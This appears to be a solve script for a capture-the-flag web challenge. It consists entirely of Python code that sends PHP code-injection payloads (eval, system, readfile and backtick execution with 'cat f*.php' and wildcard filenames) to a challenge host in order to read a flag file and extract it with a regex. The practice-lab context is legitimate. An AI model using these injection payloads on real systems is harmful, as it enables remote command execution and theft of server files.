from urllib.parse import*

s = "eval($_GET[x]);&x=system('cat flag.php')"
print(quote(s))

s2 = "get=eval($_GET[1]);&1=system(%27cat%20/flag%27);"
print(quote(s2))



import requests

url = "http://node5.anna.nssctf.cn:27183/F1l1l1l1l1lag.php"

# 最短的有效 payload: `*` 或 `?` 通配符
payloads = [
    ('`$_GET[1]`;', 'cat *.php'),
    ('`$_GET[1]`;', 'cat f*.php'),
    ('`$_GET[1]`;', 'cat ????.*'),  # flag.php 是 8 字符
    ('`$_GET[1]`;', 'cat ?????.*'),
    ('readfile($_GET[1]);', '*.php'),
    ('system($_GET[1]);', 'cat f*.php'),
]

for get_val, cmd in payloads:
    print(f"\n[+] get={get_val}, 1={cmd}")
    try:
        r = requests.get(url, params={'get': get_val, '1': cmd}, timeout=5)
        if 'flag' in r.text.lower() and len(r.text) > 1000:
            print(">>> FOUND FLAG <<<")
            print(r.text)
            break
        elif 'This is too long' not in r.text and len(r.text) < 2000:
            print(r.text[:500])
    except Exception as e:
        print(f"Error: {e}")


import requests
r = requests.get("http://node5.anna.nssctf.cn:27183/F1l1l1l1l1lag.php", params={
    'get': '`$_GET[1]`;',
    '1': 'cat f*.*'
})
print(r.text)


import requests
import re

url = "http://node5.anna.nssctf.cn:27183/F1l1l1l1l1lag.php"
r = requests.get(url, params={
    'get': '`$_GET[1]`;',
    '1': 'cat f*.*'
})

# 尝试从响应中提取 flag 格式的内容
flags = re.findall(r'flag\{[^}]+\}', r.text, re.IGNORECASE)
if flags:
    print("Found flag:", flags[0])
else:
    # 打印最后 500 个字符，可能 flag 在那里
    print(r.text[-1000:])


import requests

url = "http://node5.anna.nssctf.cn:27183/F1l1l1l1l1lag.php"
r = requests.get(url, params={
    'get': '`$_GET[1]`;',
    '1': 'cat flag.php'
})

# 打印完整的响应，特别是 </code> 之后的内容
if '</code>' in r.text:
    parts = r.text.split('</code>')
    print(parts[-1])  # 打印最后一部分
else:
    print(r.text[-2000:])